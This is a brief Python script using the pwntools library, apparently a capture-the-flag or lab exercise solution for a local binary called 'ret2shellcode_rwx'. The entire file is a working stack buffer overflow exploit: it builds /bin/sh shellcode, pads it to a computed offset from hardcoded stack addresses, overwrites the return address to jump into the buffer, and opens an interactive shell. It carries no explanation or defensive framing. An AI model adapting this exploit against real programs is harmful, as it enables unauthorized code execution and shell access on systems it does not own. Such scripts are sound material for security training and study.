#!/usr/bin/env python3
from pwn import *

EBP = 0xffffaa28
BUF = 0xffffa9bc
BUF2 = 0x804a080

shellcode = asm(shellcraft.sh())
print(f"Shellcode length: {len(shellcode)}")

OFFSET = EBP - BUF + 4

sh = process('./ret2shellcode_rwx')
sh.sendline(shellcode + (OFFSET - len(shellcode)) * b'A' + p32(BUF2))
sh.interactive()